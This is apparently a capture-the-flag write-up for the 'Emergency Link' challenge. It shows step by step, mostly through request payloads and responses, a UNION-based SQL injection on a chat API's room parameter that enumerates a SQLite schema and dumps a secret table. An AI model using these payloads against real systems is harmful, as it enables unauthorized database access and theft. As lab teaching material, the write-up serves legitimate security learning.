# Emergency Link  writeup

## 1. Find the endpoint

The build inlines the whole page config into `config.js`:

```
GET /config.js
window.SITE_CONFIG={... "chat":{"endpoint":"/api/messages","room":"emergency"} ...};
```

`index.js` calls it as `GET /api/messages?room=emergency` and draws the
returned `[{"author": ..., "text": ...}]` rows as a chat box.

## 2. Confirm the injection

```
GET /api/messages?room=emergency        -> 6 chat rows
GET /api/messages?room=emergency'       -> 500 {"error":"database error"}
GET /api/messages?room=emergency'-- -   -> the same 6 rows again
```

A lone quote breaks the statement and a comment repairs it, so `room` is pasted
into a string literal. The error is generic: no query and no database message
come back, so everything has to be read through the normal result rows.

## 3. Count the columns

Each row has two fields, so try a two-column UNION (a wrong count is just
another `database error`):

```
?room=zzz' UNION SELECT 1-- -       -> database error
?room=zzz' UNION SELECT 1,2-- -     -> [{"author":1,"text":2}]
```

`zzz` matches no room, so only the injected row comes back.

## 4. Identify the database and its tables

```
?room=zzz' UNION SELECT sqlite_version(),1-- -
-> [{"author":"3.x.y","text":1}]                       # SQLite

?room=zzz' UNION SELECT name,sql FROM sqlite_master-- -
-> messages: CREATE TABLE messages (id ..., room TEXT, author TEXT, text TEXT)
   secret:   CREATE TABLE secret (id INTEGER PRIMARY KEY, name TEXT, value TEXT)
```

## 5. Extract the flag

```
?room=zzz' UNION SELECT name,value FROM secret-- -
-> [{"author":"flag","text":"zeroday{...}"},{"author":"note","text":"admin memo: ..."}]
```

Remember to URL-encode the payload (`'` → `%27`, spaces → `%20`); `curl -G
--data-urlencode "room=..."` does it for you.


## Solver

[`solve.py`](solve.py) reads `config.js` to find the endpoint, then runs the
step 5 injection and prints the flag (stdlib only):

```bash
python3 writeup/solve.py https://YOUR-INSTANCE
```
